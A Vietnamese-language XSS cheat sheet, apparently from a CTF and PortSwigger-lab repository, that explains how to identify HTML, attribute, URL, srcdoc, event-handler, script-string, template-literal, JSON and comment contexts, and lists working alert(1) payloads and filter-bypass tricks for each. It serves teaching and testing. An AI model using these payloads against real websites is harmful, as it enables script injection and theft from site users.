# XSS theo ngữ cảnh

Cùng một payload có thể chạy ngon ở chỗ này nhưng vô dụng ở chỗ khác. Lý do: trình duyệt đọc dữ liệu của bạn theo những quy tắc khác nhau tuỳ nó nằm ở đâu (giữa thẻ, trong thuộc tính, trong mã JavaScript). Vì vậy việc đầu tiên luôn là **xác định ngữ cảnh**, rồi mới chọn payload.

> **Đã chạy thử** mọi payload trong trang trên Chromium 156, mỗi ngữ cảnh dựng lại đúng như mô tả, kèm bộ lọc giả lập tương ứng. Những dòng ghi "chưa thử" là ngoại lệ.

## Mục lục

- [Xác định ngữ cảnh](#xác-định-ngữ-cảnh)
- [Giữa các thẻ HTML](#giữa-các-thẻ-html)
- [Thuộc tính có dấu nháy](#thuộc-tính-có-dấu-nháy)
- [Thuộc tính không có dấu nháy](#thuộc-tính-không-có-dấu-nháy)
- [Thuộc tính chứa URL](#thuộc-tính-chứa-url)
- [Thuộc tính srcdoc của iframe](#thuộc-tính-srcdoc-của-iframe)
- [Thuộc tính sự kiện: onclick, onload...](#thuộc-tính-sự-kiện-onclick-onload)
- [Chuỗi trong thẻ script](#chuỗi-trong-thẻ-script)
- [Template literal](#template-literal)
- [Dữ liệu JSON trong thẻ script](#dữ-liệu-json-trong-thẻ-script)
- [Các thẻ đặc biệt: textarea, title, style, chú thích](#các-thẻ-đặc-biệt-textarea-title-style-chú-thích)
- [Khi dữ liệu nằm trong thẻ không bấm được](#khi-dữ-liệu-nằm-trong-thẻ-không-bấm-được)

## Xác định ngữ cảnh

Gửi chuỗi đánh dấu `p2h'"<>` rồi xem **mã nguồn thô** của phản hồi (Burp hoặc Ctrl+U). Với DOM XSS thì xem tab Elements của DevTools. Cách server biến đổi chuỗi cho bạn biết nhiều điều:

| Bạn thấy | Nghĩa là |
|---|---|
| `p2h'"<>` | Không lọc gì cả |
| `p2h&#039;&quot;&lt;&gt;` | Đã mã hoá HTML đầy đủ (ví dụ `htmlspecialchars` của PHP 8.1 trở lên). Giữa các thẻ thì gần như hết cửa, nhưng trong `srcdoc` hoặc thuộc tính sự kiện vẫn còn cơ hội |
| `p2h'&quot;&lt;&gt;` | Mã hoá HTML nhưng **bỏ sót dấu nháy đơn** (PHP trước 8.1 hoặc gọi với `ENT_COMPAT`). Thuộc tính dùng nháy đơn vẫn thoát ra được |
| `p2h\'\"<>` | Chỉ escape cho JavaScript, còn `<>` nguyên vẹn. Nếu đang ở trong `<script>`, hãy dùng `</script>` |
| `p2h'"` | Dấu `<>` bị xoá. Tìm cách không cần thẻ mới (thuộc tính, JavaScript) |

Nhớ tìm **mọi chỗ** chuỗi xuất hiện. Một tham số thường được in ra ở nhiều nơi (tiêu đề, thuộc tính `value`, biến JavaScript), và mỗi nơi có thể được xử lý khác nhau. Chỉ cần một chỗ yếu là đủ.

## Giữa các thẻ HTML

```html
<div>DỮ_LIỆU</div>
```

```text
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<script>alert(1)</script>
<details open ontoggle=alert(1)>
```

Nếu dữ liệu được chèn bằng `innerHTML` (thường gặp ở DOM XSS và các trang dùng JavaScript để hiển thị), `<script>` sẽ **không** chạy, còn ba payload kia vẫn chạy. Danh sách sự kiện tự kích hoạt đầy đủ nằm ở [README](README.md#payload-tự-chạy-không-cần-ai-bấm).

## Thuộc tính có dấu nháy

```html
<input value="DỮ_LIỆU">
```

**Khi `<>` còn nguyên:** đóng thuộc tính, đóng thẻ, rồi mở thẻ mới.

```text
"><img src=x onerror=alert(1)>
```

Thuộc tính dùng nháy đơn thì thay bằng `'><img src=x onerror=alert(1)>`.

**Khi `<>` bị mã hoá nhưng dấu nháy còn nguyên:** bạn không mở được thẻ mới, nhưng vẫn thêm được thuộc tính vào **chính thẻ hiện tại**.

```text
" autofocus onfocus=alert(1) x="
```

Thẻ trở thành `<input value="" autofocus onfocus=alert(1) x="">`. Phần `x="` ở cuối để "hứng" dấu nháy đóng có sẵn của trang, giữ cho HTML hợp lệ. `autofocus` làm ô nhập tự nhận focus khi tải trang, kéo theo `onfocus`. Như đã nói ở README, sự kiện này cần cửa sổ trình duyệt đang được focus.

Các sự kiện cần người dùng thao tác như `onmouseover`, `onclick` chỉ có ích khi đề bài nói rõ bot sẽ di chuột hoặc bấm vào trang.

## Thuộc tính không có dấu nháy

```html
<input value=DỮ_LIỆU>
```

Dấu cách kết thúc giá trị, phần sau trở thành thuộc tính mới. Không cần dấu nháy hay `<>` nào:

```text
x autofocus onfocus=alert(1)
```

## Thuộc tính chứa URL

```html
<a href="DỮ_LIỆU">Trang của bạn</a>
<iframe src="DỮ_LIỆU"></iframe>
```

```text
javascript:alert(1)
```

Với `<a>`, mã chỉ chạy khi có người bấm vào liên kết, nên hãy xem trang có tự bấm hoặc tự chuyển hướng không. Với `<iframe src>`, mã chạy ngay khi trang tải. Trường hợp JavaScript của trang tự gán `location = DỮ_LIỆU`, payload này cũng chạy ngay (đã thử).

Khi `javascript:` bị lọc, xem bảng cách vượt ở [Bị chặn javascript:](Vuot-Bo-Loc.md#bị-chặn-javascript).

## Thuộc tính srcdoc của iframe

```html
<iframe srcdoc="DỮ_LIỆU"></iframe>
```

`srcdoc` chứa nguyên một trang HTML. Điểm đặc biệt: giá trị thuộc tính được **giải mã thực thể HTML trước**, rồi mới được dùng làm HTML. Nên kể cả khi server đã mã hoá `<` thành `&lt;`, payload vẫn chạy:

```text
<img src=x onerror=alert(1)>
```

Server in ra `&lt;img src=x onerror=alert(1)&gt;`, trình duyệt giải mã thành `<img src=x onerror=alert(1)>` và hiển thị nó trong iframe. Đã kiểm thử với bộ lọc mã hoá `<>`.

## Thuộc tính sự kiện: onclick, onload...

```html
<a href="#" onclick="var x='DỮ_LIỆU'">Xem</a>
```

Giá trị của thuộc tính sự kiện cũng được **giải mã thực thể HTML trước khi chạy như JavaScript**. Giả sử server escape dấu `'` thành `\'` (và cả dấu `\`), nhưng không đụng tới dấu `&`. Khi đó bạn viết dấu nháy dưới dạng thực thể:

```text
&apos;-alert(1)-&apos;
```

Server thấy không có dấu nháy nào để escape. Trình duyệt giải mã `&apos;` thành `'`, và mã chạy thật sự là `var x=''-alert(1)-''`. Đã kiểm thử: bản dùng dấu nháy thường `'-alert(1)-'` bị escape và không chạy, bản dùng `&apos;` thì chạy. `&#39;` và `&#x27;` có tác dụng giống `&apos;`.

## Chuỗi trong thẻ script

```html
<script>var s='DỮ_LIỆU';</script>
```

| Server xử lý thế nào | Payload |
|---|---|
| Không xử lý gì | `';alert(1)//` hoặc `'-alert(1)-'` |
| Escape `'` thành `\'` nhưng quên escape dấu `\` | `\';alert(1)//` |
| Escape cả `'` và `\` | `</script><img src=x onerror=alert(1)>` |
| Mã hoá `<>` nhưng không escape `'` | `'-alert(1)-'` |
| Chuỗi dùng nháy kép | `"-alert(1)-"` |

Giải thích từng mẹo:

- `'-alert(1)-'` tạo ra biểu thức `''-alert(1)-''`. JavaScript phải gọi `alert(1)` để tính phép trừ, và câu lệnh vẫn hợp lệ nên không cần chú thích phần còn lại.
- `\';alert(1)//`: server thêm `\` trước dấu nháy, được `\\';alert(1)//`. Hai dấu `\` đứng cạnh nhau là một ký tự `\` bình thường, nên dấu nháy phía sau vẫn đóng chuỗi.
- `</script>`: trình duyệt **phân tích HTML trước, JavaScript sau**. Gặp `</script>` ở bất kỳ đâu (kể cả giữa một chuỗi JavaScript), nó kết thúc thẻ script ngay. Đoạn script cũ bị lỗi cú pháp và bị bỏ qua, còn thẻ `<img>` phía sau được hiển thị bình thường.

## Template literal

```html
<script>var s=`DỮ_LIỆU`;</script>
```

```text
${alert(1)}
```

Bên trong dấu backtick, `${...}` là biểu thức được tính ngay. Payload chạy cả khi `< > ' " \` đều đã bị escape, miễn là `$` và `{` còn nguyên.

## Dữ liệu JSON trong thẻ script

```html
<script>var data = {"q": "DỮ_LIỆU"};</script>
```

Server thường tạo đoạn này bằng hàm chuyển sang JSON, hàm đó escape dấu `"` nên bạn không thoát khỏi chuỗi được. Nhưng hãy thử `</script>`:

```text
</script><img src=x onerror=alert(1)>
```

`JSON.stringify` của Node.js và `json.dumps` của Python **không** escape `<` hay `/`, nên payload này chạy. `json_encode` của PHP thì mặc định viết `/` thành `\/`, chặn được trò này (trừ khi lập trình viên dùng cờ `JSON_UNESCAPED_SLASHES`). Nguyên lý `</script>` đã chạy thử ở mục trước. Phần so sánh các hàm JSON là theo tài liệu của từng ngôn ngữ.

## Các thẻ đặc biệt: textarea, title, style, chú thích

Nội dung bên trong các thẻ này **không được phân tích như HTML** cho tới khi gặp thẻ đóng. Vì vậy `<img>` đặt bên trong chỉ là chữ. Cách xử lý: đóng thẻ trước.

| Ngữ cảnh | Payload |
|---|---|
| `<textarea>DỮ_LIỆU</textarea>` | `</textarea><img src=x onerror=alert(1)>` |
| `<title>DỮ_LIỆU</title>` | `</title><img src=x onerror=alert(1)>` |
| `<style>DỮ_LIỆU</style>` | `</style><img src=x onerror=alert(1)>` |
| `<!-- DỮ_LIỆU -->` | `--><img src=x onerror=alert(1)>` |
| Chú thích, khi `-->` bị lọc | `--!><img src=x onerror=alert(1)>` |

Dòng cuối là một chi tiết thú vị của HTML: `--!>` cũng kết thúc chú thích (trình duyệt coi đó là lỗi nhỏ và bỏ qua), nên bộ lọc chỉ tìm `-->` sẽ bị lọt.

## Khi dữ liệu nằm trong thẻ không bấm được

Một số chỗ không có cách nào tự kích hoạt sự kiện:

```html
<link rel="canonical" href='https://site/?q=DỮ_LIỆU'>
<input type="hidden" name="q" value="DỮ_LIỆU">
```

Thẻ `<link>` không hiển thị, `<input type="hidden">` không nhận focus. Kỹ thuật được biết đến là thuộc tính `accesskey` (chưa thử):

```text
'accesskey='x'onclick='alert(1)
```

Sự kiện chỉ chạy khi nạn nhân **bấm phím tắt truy cập** của trình duyệt (Alt+X hoặc Alt+Shift+X tuỳ trình duyệt và hệ điều hành). Vì cần người thật thao tác, cách này hiếm khi dùng được với bot, trừ khi đề bài mô tả bot bấm phím. PortSwigger có lab riêng cho trường hợp này, payload nằm trong thư mục `PayLoadsLabPortSwigger`.
